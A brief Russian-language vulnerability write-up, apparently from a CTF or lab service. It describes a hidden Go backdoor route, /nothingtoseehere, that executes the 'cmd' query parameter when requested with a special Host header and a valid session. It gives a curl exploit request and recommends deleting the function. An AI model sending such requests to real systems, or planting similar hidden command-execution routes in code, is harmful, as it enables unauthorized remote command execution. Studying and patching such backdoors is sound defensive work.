## Описание уязвимости

В исходном коде содержалась функция `frontPorch`, которая исполняла команду в переданной переменной `cmd` и возвращала вывод этой команды. Для доступа к ней требовалось выполнить несколько условий:

1) Значение заголовка `Header` должно было равняться `nothing.to.see.here`
2) Пользователь должен быть быть авторизован.
```go
authRoutes.HandleFunc("/nothingtoseehere", frontPorch).
    Host("nothing.to.see.here").
    Methods("GET")
```

## Эксплуатация

Пример запроса, эксплуатирующего данную уязвимость:

```bash
curl 'http://$IP:8083/api/nothingtoseehere?cmd=id' --cookie 'session=$SESSION_COOKIE' -H 'Host: nothing.to.see.here'
```

## Методы исправления

Удалить эту функцию)
